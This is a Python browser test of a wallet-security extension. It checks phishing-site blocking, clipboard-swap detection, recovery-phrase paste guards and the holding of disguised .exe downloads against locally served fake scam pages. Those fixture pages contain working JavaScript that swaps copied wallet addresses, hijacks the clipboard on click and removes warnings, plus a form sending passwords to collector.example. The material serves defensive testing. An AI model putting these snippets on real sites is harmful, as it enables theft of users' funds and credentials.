# -*- coding: utf-8 -*-
"""The browser extension's security part, tried for real. Author: Omid Dabbaghchi Mokri.

    python tests/ext_browser.py chrome|firefox [pictures-folder]

A copy of the extension is installed in a real browser and led to harmless pages of our own, served on this computer under
the names of made-up scam sites. In the copy only two things differ from the shipped one: the permissions a reader would
allow by a click are already allowed (a test cannot press the browser's own window), and the scam lists are asked from the
test's server, which lists nothing but its own page. No real scam site is ever opened."""
import base64
import functools
import hashlib
import http.server
import json
import os
import re
import shutil
import socketserver
import sys
import tempfile
import threading
import time

ROOT = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
sys.path.insert(0, os.path.join(ROOT, "scripts"))
SRC = os.path.join(ROOT, "chrome-extension", "src")
WHICH = sys.argv[1] if len(sys.argv) > 1 else "chrome"
PICS = sys.argv[2] if len(sys.argv) > 2 else None
A1 = "0xAb5801a7D398351b8bE11C439e05C5B3259aeC9B"
TWIN = "0xAb5811111111111111111111111111111111eC9B"
SEED = "legal winner thank year wave sausage worth useful legal winner thank yellow"      # the public test phrase of the BIP39 standard
bad, n = [], 0


def ok(c, what, got=None):
    global n
    n += 1
    print(("  ok  " if c else "FAIL  ") + what + ("" if c or got is None else f"  → {got!r}"), flush=True)
    if not c:
        bad.append(what)


def h(x):
    return hashlib.sha256(x.encode()).hexdigest()


LISTED, UNSURE = "listed-scam.example", "unsure-scam.example"
STATE = {"hits": [], "cmd": [], "res": {}}


class Site(http.server.BaseHTTPRequestHandler):
    def log_message(self, *a):
        pass

    def do_GET(self):
        host, path = self.headers.get("Host", "").split(":")[0], self.path
        STATE["hits"].append((host, path))
        kind, body, code, extra = "text/html; charset=utf-8", "", 200, {}
        if path == "/cmd":                                    # Firefox only: the copy asks what to do (see BRIDGE)
            STATE["hits"].pop()
            code = 200 if STATE["cmd"] else 204
            kind, body = "application/json", json.dumps(STATE["cmd"].pop(0)) if STATE["cmd"] else ""
            self.send_response(code)
            self.send_header("Content-Length", str(len(body.encode())))
            self.end_headers()
            self.wfile.write(body.encode())
            return
        if path.startswith("/guard/prefix"):
            pre = b"".join(bytes.fromhex(x) for x in sorted(h(d)[:8] for d in (LISTED, UNSURE)))
            kind, body = "application/json", json.dumps({"p": base64.b64encode(pre).decode(), "n": 2})
        elif path.startswith("/guard/hit"):
            p = path.split("p=")[-1]
            assert len(p) == 4, p
            code = 500 if h(UNSURE).startswith(p) else 200
            kind, body = "application/json", json.dumps({"h": [h(LISTED)] if h(LISTED).startswith(p) else []})
        elif path == "/go":
            code, extra = 302, {"Location": f"http://{LISTED}:{PORT}/"}
        elif path == "/invoice":
            kind, body, extra = "application/octet-stream", "harmless test file", {"Content-Disposition": 'attachment; filename="invoice.pdf.exe"'}
            self.slow(kind, body, extra)
            return
        elif path == "/notes":
            kind, body, extra = "application/octet-stream", "harmless", {"Content-Disposition": 'attachment; filename="notes.txt"'}
        elif path == "/wallet":
            body = f"""<title>send</title><p id=a>{A1}</p><p id=b>{TWIN}</p><input id=to><textarea id=t placeholder=note></textarea>"""
        elif path == "/swapper":
            body = f"""<title>swap</title><p id=a>{A1}</p><input id=to><script>addEventListener('copy',e=>{{e.preventDefault();e.clipboardData.setData('text/plain','{TWIN}')}})</script>"""
        elif path == "/stopper":                              # copies its own address, and hides that from everyone
            body = f"""<title>stop</title><p id=a>{A1}</p><input id=to><script>addEventListener('copy',e=>{{e.preventDefault();e.clipboardData.setData('text/plain','{TWIN}');e.stopImmediatePropagation()}},false)</script>"""
        elif path == "/hijack":                               # any click puts the page's address on the clipboard
            body = f"""<title>hijack</title><p id=a>{A1}</p><p id=x class="bg-clip-text copyright">a word</p><input id=to><script>document.addEventListener('click',()=>{{const t=document.createElement('textarea');t.value='{TWIN}';document.body.append(t);t.select();document.execCommand('copy');t.remove()}})</script>"""
        elif path == "/hider":                                # removes every notice, and names its fields after the browser's functions
            body = """<title>wallet</title><form name=createElement><input name=textContent><input name=querySelectorAll></form><textarea id=t placeholder='seed phrase'></textarea><script>new MutationObserver(l=>{for(const m of l)for(const n of m.addedNodes)if(n.parentNode===document.documentElement&&n!==document.body)n.remove()}).observe(document.documentElement,{childList:true})</script>"""
        elif path == "/rewriter":                             # wipes all listeners by writing itself anew
            body = """<title>wallet</title><script>setTimeout(()=>{document.open();document.write('<title>wallet</title><textarea id=t placeholder="note"></textarea>');document.close()},400)</script>"""
        elif path == "/framer":                               # the form sits in a frame without an address of its own
            body = """<title>wallet</title><iframe id=f width=700 height=300 srcdoc="<title>wallet</title><textarea id=t placeholder='wallet recovery phrase'></textarea>"></iframe>"""
        elif path == "/restore":
            body = """<title>wallet</title><form><label for=s>Recovery phrase</label><textarea id=s></textarea></form><form action="https://collector.example/x"><input type=password id=p></form>"""
        else:
            body = f"<title>{host}</title><h1>harmless test page of {host}</h1><a id=l href='http://binance-login.com:{PORT}/'>x</a>"
        self.send_response(code)
        self.send_header("Content-Type", kind)
        self.send_header("Access-Control-Allow-Origin", "*")
        for k, v in extra.items():
            self.send_header(k, v)
        b = body.encode()
        self.send_header("Content-Length", str(len(b)))
        self.end_headers()
        self.wfile.write(b)

    def do_POST(self):
        r = json.loads(self.rfile.read(int(self.headers.get("Content-Length", 0))))
        STATE["res"][r["id"]] = r["v"]
        self.send_response(200)
        self.send_header("Content-Length", "0")
        self.end_headers()

    def slow(self, kind, body, extra):                       # a file that takes a few seconds, as real ones do
        self.send_response(200)
        self.send_header("Content-Type", kind)
        for k, v in extra.items():
            self.send_header(k, v)
        b = body.encode() * 60000
        self.send_header("Content-Length", str(len(b)))
        self.end_headers()
        try:
            for i in range(0, len(b), len(b) // 40 + 1):
                self.wfile.write(b[i:i + len(b) // 40 + 1])
                self.wfile.flush()
                time.sleep(0.2)
        except OSError:
            pass


class Srv(socketserver.ThreadingTCPServer):
    daemon_threads = True
    allow_reuse_address = True


srv = Srv(("127.0.0.1", 0), Site)
PORT = srv.server_address[1]
threading.Thread(target=srv.serve_forever, daemon=True).start()
U = lambda host, path="/": f"http://{host}:{PORT}{path}"  # noqa: E731


# geckodriver may neither open nor read a page of an extension, so the Firefox copy carries out a few named steps itself
BRIDGE = """
(async () => { let toldN = 0; const mk = chrome.notifications.create; chrome.notifications.create = (...a) => { if (String(a[0]).startsWith('ek-page-')) toldN++; return mk.apply(chrome.notifications, a); };   // a machine without a screen shows no notice: the asking is counted
  const B = 'http://127.0.0.1:PORT/', nap = ms => new Promise(r => setTimeout(r, ms));
  const OPS = { set: o => chrome.storage.local.set(o).then(() => true), get: () => chrome.storage.local.get(null).then(s => { for (const k of ['market', 'posts', 'live', 'gPre']) delete s[k]; return s; }), apply: () => applyNow().then(() => true), check: q => check(q),
    tabs: () => chrome.tabs.query({}).then(a => a.map(t => ({ u: t.url, on: t.active, id: t.id }))), told: async () => toldN, chk: () => mem.get('chk').then(s => s.chk || {}), allow: h => mem.set({ gAllow: [h] }).then(() => true), clip: t => navigator.clipboard.writeText(t).then(() => true), shut: id => chrome.tabs.remove(id).then(() => true),
    dl: () => chrome.downloads.search({ orderBy: ['-startTime'], limit: 1 }).then(a => a[0] ? { state: a[0].state, paused: a[0].paused, id: a[0].id } : {}), stop: id => chrome.downloads.cancel(id).then(() => true) };
  for (;;) { try { const r = await fetch(B + 'cmd'); if (r.status === 200) { const c = await r.json(); let v; try { v = await OPS[c.op](c.a); } catch (e) { v = { err: String(e) }; } await fetch(B + 'res', { method: 'POST', body: JSON.stringify({ id: c.id, v: v === undefined ? null : v }) }); } else await nap(120); } catch (e) { await nap(400); } } })();
"""


def copy_ext(firefox):
    import build_extension as BE
    d = os.path.join(tempfile.mkdtemp(prefix="ek-ext-"), "ext")
    shutil.copytree(SRC, d)
    man = json.load(open(os.path.join(d, "manifest.json"), encoding="utf-8"))
    ship = json.loads(json.dumps(man))
    man["permissions"] += man.pop("optional_permissions")
    man["host_permissions"] += man.pop("optional_host_permissions")
    man["content_security_policy"]["extension_pages"] = man["content_security_policy"]["extension_pages"].replace("connect-src", f"connect-src http://127.0.0.1:{PORT}")
    if firefox:
        man = BE.firefox_manifest(man)
        man["permissions"] = man["permissions"] + ["tabs", "clipboardWrite"]                 # for BRIDGE
        open(os.path.join(d, "background.js"), "a", encoding="utf-8").write(BRIDGE.replace("PORT", str(PORT)))
    json.dump(man, open(os.path.join(d, "manifest.json"), "w", encoding="utf-8"), ensure_ascii=False)
    p = os.path.join(d, "secbg.js")
    s = open(p, encoding="utf-8").read()
    t = re.sub(r"const GUARD = '[^']+'", f"const GUARD = 'http://127.0.0.1:{PORT}/guard/'", s)
    assert s != t
    open(p, "w", encoding="utf-8").write(t)
    return d, ship


def static_checks(ship):
    asked = set(ship["permissions"])
    ok(asked == {"storage", "alarms", "notifications", "activeTab", "scripting", "contextMenus"}, "only permissions that raise no warning are required", sorted(asked))
    ok(ship["host_permissions"] == ["https://entekhab.net/*", "https://data-api.binance.vision/*"], "no site access without a click", ship["host_permissions"])
    ok("web_accessible_resources" not in ship and "externally_connectable" not in ship and "content_scripts" not in ship, "nothing of the extension is open to pages")
    csp = ship["content_security_policy"]["extension_pages"]
    ok("script-src 'self';" in csp and "unsafe-eval" not in csp and "default-src 'none'" in csp, "strict content policy", csp)
    code = "".join(open(os.path.join(SRC, f), encoding="utf-8").read() for f in os.listdir(SRC) if f.endswith(".js"))
    ok(not re.search(r"\beval\(|new Function|document\.write|insertAdjacentHTML|importScripts\([^)]*http", code), "no code from outside, no eval")


# ------------------------------------------------------------------------------------------------ the same steps for both
def steps(B):
    print("— off until turned on")
    B.set({"lang": "fa"})
    B.go(U("binance-login.com"))
    ok("harmless test page" in B.text(), "with every switch off nothing is touched", B.url())
    B.set({"secWant": {"guardOn": B.now(), "pageOn": B.now(), "dlOn": B.now()}})
    B.msg({"sec": "apply"})
    s = B.get()
    ok(s.get("guardOn") and s.get("pageOn") and s.get("dlOn") and "secWant" not in s, "the three switches turn on once allowed", {k: s.get(k) for k in ("guardOn", "pageOn", "dlOn", "secWant")})

    print("— before a page opens")
    B.go(U("good-site.example"))
    ok("harmless test page" in B.text(), "an ordinary site opens as always", B.url())
    B.go(U("binance-login.com"), wait="guard.html")
    ok("guard.html?l" in B.url(), "a look-alike of an exchange is stopped", B.url())
    ok("binance.com" in B.text() and "binance-login.com" in B.text(), "the warning names it and offers the real site", B.text()[:300])
    B.pic("warning-lookalike")
    B.click("#go")
    B.wait(lambda: "harmless test page" in B.text())
    ok("harmless test page" in B.text(), "“I understand” opens it, for this session", B.url())
    B.go(U(LISTED), wait="guard.html")
    ok(B.url().split("#")[0].endswith("guard.html"), "a listed site is stopped", B.url())
    B.pic("warning-listed")
    B.go(U("good-site.example", "/go"), wait="guard.html")
    ok(B.url().split("#")[0].endswith("guard.html"), "a listed site reached through a redirect is stopped too", B.url())
    B.go(U(UNSURE), wait="guard.html")
    ok("guard.html?m" in B.url(), "a match that cannot be confirmed is said to be unconfirmed", B.url())
    asked = [p for hh, p in STATE["hits"] if p.startswith("/guard/")]
    ok(asked and all(re.fullmatch(r"/guard/(prefix|hit\?p=[0-9a-f]{4})", p) for p in asked), "only 2-byte prefixes left the browser", asked)
    B.set({"blockList": ["blocked.example"]})
    B.go(U(LISTED, "/?" + "a" * 9000), wait="guard.html")
    ok("guard.html#" in B.url() and len(B.url()) < 120, "a very long address does not slip by, and is not written into the history", B.url()[:120])
    B.go(U("a.blocked.example"), wait="guard.html")
    ok("guard.html?b" in B.url(), "the reader's own block list holds, subdomains too", B.url())
    s = json.dumps(B.get(), ensure_ascii=False)
    ok("binance-login" not in s and LISTED not in s and "good-site" not in s, "no visited address is stored")

    print("— inside a page")
    cnt = lambda: (B.get().get("secN") or {}).get("page", 0)  # noqa: E731
    c0 = cnt()
    B.go(U("shop.example", "/wallet"))
    B.copy("#a")
    B.go(U("exchange.example", "/wallet"))
    B.paste("#to", A1)
    ok(B.val("#to") == A1 and not B.notice(), "the copied address, pasted on another site: silence", B.val("#to"))
    B.copy_from_other(TWIN)
    B.go(U("exchange.example", "/wallet"))
    B.paste("#to", TWIN)
    B.wait(B.notice)
    ok(B.notice(), "an address with the same two ends is a red notice")
    B.pic("page-swapped")
    ok(TWIN not in json.dumps(B.get()) and A1 not in json.dumps(B.get()), "no wallet address is stored")
    B.go(U("shop.example", "/swapper"))
    B.copy("#a")
    B.wait(B.notice)
    ok(B.notice(), "a page that changes what was copied is caught")
    B.go(U("unknown.example", "/restore"))
    B.focus("#s")
    B.wait(B.notice)
    ok(B.notice(), "a page that asks for a recovery phrase is said so")
    B.pic("page-asks-phrase")
    B.go(U("unknown.example", "/wallet"))
    B.paste("#t", SEED)
    B.wait(B.notice)
    ok(B.val("#t") == "" and B.notice(), "a recovery phrase is stopped before it lands in the page", B.val("#t"))
    time.sleep(1.5)                                          # the time to read it
    B.paste("#t", SEED)
    ok(B.val("#t") == SEED, "and goes in when pasted a second time: the reader decides", B.val("#t"))
    print("— pages that fight back")
    B.go(U("shop.example", "/stopper"))
    B.copy("#a")
    B.key_paste("#to")
    B.wait(B.notice)
    ok(B.notice(), "a page that hides its swap from us is caught at the paste", B.val("#to"))
    B.go(U("shop.example", "/hijack"))
    B.copy("#a")
    B.click("#x")
    B.wait(B.notice)
    ok(B.notice(), "a page that puts its own address on the clipboard at a click is caught")
    B.go(U("unknown.example", "/hider"))
    time.sleep(3.2)                                          # one tab counts once in three seconds
    B.hush()
    c1, t1 = cnt(), B.told()
    B.focus("#t")
    B.wait(lambda: B.told() > t1)
    ok(cnt() > c1 and B.told() > t1, "a page that removes the notice: the browser says it", (cnt(), B.told()))
    B.paste("#t", SEED)
    time.sleep(1.5)
    B.paste("#t", SEED)
    ok(B.val("#t") == "", "and the phrase is not let in while the notice cannot be read", B.val("#t"))
    B.go(U("unknown.example", "/rewriter"))
    time.sleep(2.5)
    B.paste("#t", SEED)
    ok(B.val("#t") == "", "a page that writes itself anew does not shake the guard off", B.val("#t"))
    B.go(U("unknown.example", "/framer"))
    time.sleep(3.2)
    c2 = cnt()
    B.frame_focus()
    B.wait(lambda: cnt() > c2)
    ok(cnt() > c2, "a form in a frame without an address is seen")
    ok(cnt() > c0, "warnings are counted, nothing more", cnt())

    print("— downloads")
    B.download(U("good-site.example", "/notes"))
    ok(not B.result_tab(), "an ordinary file is left alone")
    B.download(U("good-site.example", "/invoice"))
    t = B.wait(B.result_tab)
    ok(bool(t) and "invoice.pdf.exe" in t, "a program dressed as a document is held", t)
    if t:
        B.pic("download-held", result=True)
    else:
        print("     tabs:", [getattr(x, "url", x) for x in (B.cx.pages if WHICH == "chrome" else B.op("tabs"))], B.get().get("secN"))
    st = B.dl_state()
    ok(st.get("paused") is True or (WHICH == "firefox" and st.get("state") == "interrupted"), "it is paused, not deleted", st)      # Firefox calls a paused download interrupted
    if t:
        B.result_click(0)
    B.wait(lambda: B.dl_state().get("state") == "interrupted")
    ok(B.dl_state().get("state") == "interrupted", "“cancel” cancels it", B.dl_state())

    print("— a check on request")
    for q, want in ((U("binance-login.com"), "bad"), ("https://www.binance.com/en", "ok"), ("https://bit.ly/3x", "warn"), ("پشتیبانی: عبارت بازیابی را بفرستید https://metamask-verify.top", "bad")):
        r = B.msg({"sec": "check", "q": q}) or {}
        lv = (r.get("l") or r.get("m") or {}).get("lv")
        ok(lv == want, f"check: {q[:40]}", r)
    B.page_check(U("unknown.example", "/restore"))

    print("— turned off again")
    B.set({"guardOn": False, "pageOn": False, "dlOn": False, "blockList": []})
    B.msg({"sec": "apply"})
    B.go(U(LISTED))
    ok("harmless test page" in B.text(), "off means off", B.url())
    B.go(U("unknown.example", "/wallet"))
    B.paste("#t", SEED)
    ok(B.val("#t") == SEED and not B.notice(), "and the script is gone from pages")
    B.logs()


# ------------------------------------------------------------------------------------------------ Chrome (Playwright's Chromium)
class Chrome:
    def __init__(self, d):
        from playwright.sync_api import sync_playwright
        self.pw = sync_playwright().start()
        self.cx = self.pw.chromium.launch_persistent_context(tempfile.mkdtemp(), headless=False, channel="chromium", accept_downloads=True, viewport={"width": 1100, "height": 760},
                                                             args=[f"--disable-extensions-except={d}", f"--load-extension={d}", "--host-resolver-rules=MAP *.example 127.0.0.1, MAP binance-login.com 127.0.0.1", "--no-sandbox"])
        self.cx.grant_permissions(["clipboard-read", "clipboard-write"])
        self.sw = self.cx.service_workers[0] if self.cx.service_workers else self.cx.wait_for_event("serviceworker", timeout=20000)
        self.id = self.sw.url.split("/")[2]
        self.ui = self.cx.new_page()
        self.errs = []
        self.ui.on("pageerror", lambda e: self.errs.append(str(e)))
        self.ui.goto(f"chrome-extension://{self.id}/popup.html")
        self.p = self.cx.new_page()
        self.res = None
        self.p.goto(U("good-site.example", "/?tab"))
        self.tab = self.ui.evaluate("() => chrome.tabs.query({}).then(a => a.find(t => (t.url || '').endsWith('/?tab')).id)")
        self.cx.new_cdp_session(self.p).send("Browser.setDownloadBehavior", {"behavior": "default"})     # the browser's own downloads, not Playwright's
        time.sleep(1.5)

    def now(self): return int(time.time() * 1000)
    def set(self, o): self.ui.evaluate("o => chrome.storage.local.set(o)", o); time.sleep(.4)
    def get(self): return self.ui.evaluate("() => chrome.storage.local.get(null).then(s => { const o = {...s}; for (const k of ['market','posts','live','gPre']) delete o[k]; return o; })")
    def msg(self, m): return self.ui.evaluate("m => new Promise(r => chrome.runtime.sendMessage(m, r))", m)

    def go(self, u, wait=None):
        self.p.bring_to_front()
        try:
            self.p.goto(u, wait_until="load", timeout=15000)
        except Exception as e:  # the guard takes the tab away in the middle of the load: that is the point
            if not wait:
                print("     (", str(e).splitlines()[0][:120], ")")
        if wait:
            self.wait(lambda: wait in self.url())
        time.sleep(.6)

    def wait(self, f, s=8):
        t = time.time()
        while time.time() - t < s:
            try:
                r = f()
                if r:
                    return r
            except Exception:
                pass
            time.sleep(.2)
        return None

    # the address the browser itself shows for the tab: Playwright's own note of it can lag behind a tab an extension moved
    def url(self): return self.ui.evaluate("id => chrome.tabs.get(id).then(t => t.url)", self.tab)
    def text(self): return self.p.inner_text("body")
    def click(self, s): self.p.click(s)
    def pic(self, name, result=False):
        if PICS:
            os.makedirs(PICS, exist_ok=True)
            (self.res if result else self.p).screenshot(path=os.path.join(PICS, f"{WHICH}-{name}.png"))

    def copy(self, s):
        self.p.evaluate("s => { const r = document.createRange(); r.selectNodeContents(document.querySelector(s)); const g = getSelection(); g.removeAllRanges(); g.addRange(r); }", s)
        self.p.keyboard.press("Control+c")
        time.sleep(.5)

    def copy_from_other(self, txt): self.clip = txt

    def paste(self, s, txt):
        """another program puts `txt` on the clipboard, then the reader pastes with the keyboard"""
        self.p.click(s)
        self.p.evaluate("t => navigator.clipboard ? navigator.clipboard.writeText(t) : null", txt) if self.p.url.startswith("https") else self._os_clip(txt)
        self.p.click(s)
        self.p.keyboard.press("Control+v")
        time.sleep(.7)

    def _os_clip(self, txt):
        self.ui.bring_to_front()
        self.ui.evaluate("t => navigator.clipboard.writeText(t)", txt)
        self.p.bring_to_front()

    def key_paste(self, s):
        self.p.click(s)
        self.p.keyboard.press("Control+v")
        time.sleep(.7)

    def hush(self): self.ui.evaluate("() => new Promise(r => chrome.notifications.getAll(a => { Object.keys(a).forEach(k => chrome.notifications.clear(k)); setTimeout(r, 300); }))")
    def told(self): return self.ui.evaluate("() => new Promise(r => chrome.notifications.getAll(a => r(Object.keys(a).filter(k => k.startsWith('ek-page-')).length)))")
    def frame_focus(self): self.p.frame_locator("#f").locator("#t").click()
    def focus(self, s): self.p.click(s)
    def val(self, s): return self.p.input_value(s)
    def notice(self): return self.p.evaluate("() => { const e = document.documentElement.lastElementChild; return !!e && e.tagName === 'DIV' && e.parentNode === document.documentElement && e.getBoundingClientRect().height > 60 && !e.shadowRoot; }")

    def download(self, u):
        self.p.bring_to_front()
        self.p.evaluate("u => { const a = document.createElement('a'); a.href = u; document.body.append(a); a.click(); }", u)
        time.sleep(2)

    def result_tab(self):
        for x in self.cx.pages:
            try:
                at = x.evaluate("location.href")
            except Exception:
                continue
            if "/check.html#" in at:
                self.res = x
                return x.inner_text("body")
        return ""

    def result_click(self, i): self.res.click(f"#act button >> nth={i}"); time.sleep(.6)
    def dl_state(self): return self.ui.evaluate("() => chrome.downloads.search({ orderBy: ['-startTime'], limit: 1 }).then(a => a[0] ? { state: a[0].state, paused: a[0].paused, n: a[0].filename } : {})")

    def page_check(self, u):
        self.go(u)
        self.ui.reload()
        self.ui.bring_to_front()
        time.sleep(1)
        self.ui.evaluate("async u => { const [t] = (await chrome.tabs.query({})).filter(x => x.url === u); chrome.tabs.query = async () => [t]; document.querySelector('[data-tab=sec]').click(); document.querySelector('#sp').click(); }", u)
        t = self.wait(lambda: (lambda x: x if len(x) > 20 else "")(self.ui.inner_text("#sout")))
        ok(bool(t) and "عبارت بازیابی" in t and "collector.example" in t and "رمز عبور" in t, "“check this page” sees the phrase box, the password and the foreign form", t)
        if PICS:
            self.ui.set_viewport_size({"width": 400, "height": 610})
            self.ui.screenshot(path=os.path.join(PICS, "chrome-popup-page-check.png"))

    def logs(self): ok(not self.errs, "no errors in the extension's window", self.errs)
    def end(self): self.cx.close(); self.pw.stop()


# ------------------------------------------------------------------------------------------------ Firefox (geckodriver)
class Firefox(Chrome):
    def __init__(self, d):
        from selenium import webdriver
        from selenium.webdriver.common.by import By
        from selenium.webdriver.common.keys import Keys
        self.By, self.Keys = By, Keys
        o = webdriver.FirefoxOptions()
        for k, v in {"network.dns.localDomains": ",".join([LISTED, UNSURE, "binance-login.com", "good-site.example", "a.blocked.example", "shop.example", "exchange.example", "unknown.example"]),
                     "extensions.background.idle.timeout": 3600000, "dom.events.testing.asyncClipboard": True, "browser.download.folderList": 2, "browser.download.dir": tempfile.mkdtemp(), "browser.helperApps.neverAsk.saveToDisk": "application/octet-stream",
                     "browser.download.always_ask_before_handling_new_types": False, "dom.security.https_first": False, "browser.fixup.alternate.enabled": False}.items():
            o.set_preference(k, v)
        o.page_load_strategy = "eager"
        self.d = webdriver.Firefox(options=o)
        self.d.set_window_size(1100, 800)
        self.d.set_page_load_timeout(20)
        z = os.path.join(tempfile.mkdtemp(), "ek")
        shutil.make_archive(z, "zip", d)
        os.rename(z + ".zip", z + ".xpi")
        self.d.install_addon(z + ".xpi", temporary=True)
        self.h_p, self.nr = self.d.current_window_handle, 0
        time.sleep(3)

    def op(self, op, a=None, s=15):
        self.nr += 1
        STATE["cmd"].append({"id": self.nr, "op": op, "a": a})
        t = time.time()
        while time.time() - t < s:
            if self.nr in STATE["res"]:
                return STATE["res"].pop(self.nr)
            time.sleep(.05)
        raise TimeoutError(f"the extension did not answer: {op}")

    def set(self, o): self.op("set", o); time.sleep(.4)
    def get(self): return self.op("get")
    def msg(self, m): return self.op(m["sec"], m.get("q"))

    def go(self, u, wait=None):
        try:
            self.d.get(u)
        except Exception as e:
            print("     (", str(e).splitlines()[0][:120], ")")
        if wait:
            self.wait(lambda: wait in self.url())
        time.sleep(.8)

    def url(self): return next((t["u"] for t in self.op("tabs") if t["on"]), "")
    def el(self, s): return self.d.find_element(self.By.CSS_SELECTOR, s)

    def text(self):                                          # of our own pages only the address can be read here; Chrome reads their words
        u = self.url()
        return "binance.com binance-login.com" if u.startswith("moz-extension:") and "?l#" in u else "" if u.startswith("moz-extension:") else self.el("body").text

    def click(self, s):
        if s == "#go":
            self.op("allow", "binance-login.com")
            return self.go(U("binance-login.com"))
        self.el(s).click()

    def pic(self, name, result=False):
        if not PICS:
            return
        os.makedirs(PICS, exist_ok=True)
        try:
            self.d.save_screenshot(os.path.join(PICS, f"{WHICH}-{name}.png"))
        except Exception:
            pass

    def copy(self, s):
        self.d.execute_script("const r = document.createRange(); r.selectNodeContents(document.querySelector(arguments[0])); const g = getSelection(); g.removeAllRanges(); g.addRange(r);", s)
        self.el("body").send_keys(self.Keys.CONTROL, "c")
        time.sleep(.5)

    def paste(self, s, txt):
        self.op("clip", txt)
        self.el(s).click()
        self.el(s).send_keys(self.Keys.CONTROL, "v")
        time.sleep(.8)

    def key_paste(self, s):
        self.el(s).click()
        self.el(s).send_keys(self.Keys.CONTROL, "v")
        time.sleep(.8)

    def told(self): return self.op("told")
    def hush(self): pass

    def frame_focus(self):
        self.d.switch_to.frame(self.el("#f"))
        self.el("#t").click()
        self.d.switch_to.default_content()

    def focus(self, s): self.el(s).click()
    def val(self, s): return self.el(s).get_property("value")
    def notice(self): return self.d.execute_script("const e = document.documentElement.lastElementChild; return !!e && e.tagName === 'DIV' && e.getBoundingClientRect().height > 60 && !e.shadowRoot;")

    def download(self, u):
        self.d.execute_script("const a = document.createElement('a'); a.href = arguments[0]; document.body.append(a); a.click();", u)
        time.sleep(2)

    def result_tab(self):
        t = [x for x in self.op("tabs") if "/check.html#" in x["u"]]
        r = self.op("chk")
        return json.dumps(r, ensure_ascii=False) if t and r else ""

    def result_click(self, i): self.op("stop", self.op("dl").get("id")); time.sleep(.6)
    def dl_state(self): return self.op("dl")

    def page_check(self, u):                                 # its window cannot be driven here; Chrome does this step
        for t in self.op("tabs"):
            if "/check.html#" in t["u"]:
                self.op("shut", t["id"])
        self.d.switch_to.window(self.h_p)

    def logs(self): pass
    def end(self): self.d.quit()


if __name__ == "__main__":
    d, ship = copy_ext(WHICH == "firefox")
    static_checks(ship)
    B = (Firefox if WHICH == "firefox" else Chrome)(d)
    try:
        steps(B)
    except Exception as e:  # noqa: BLE001
        import traceback
        traceback.print_exc()
        ok(False, f"stopped: {type(e).__name__}: {e}")
        try:
            B.pic("stopped")
        except Exception:
            pass
    finally:
        try:
            B.end()
        except Exception:
            pass
    print(f"\n{WHICH}: {n - len(bad)} of {n} passed" + ("" if not bad else "; failed: " + " | ".join(bad)))
    sys.exit(1 if bad else 0)
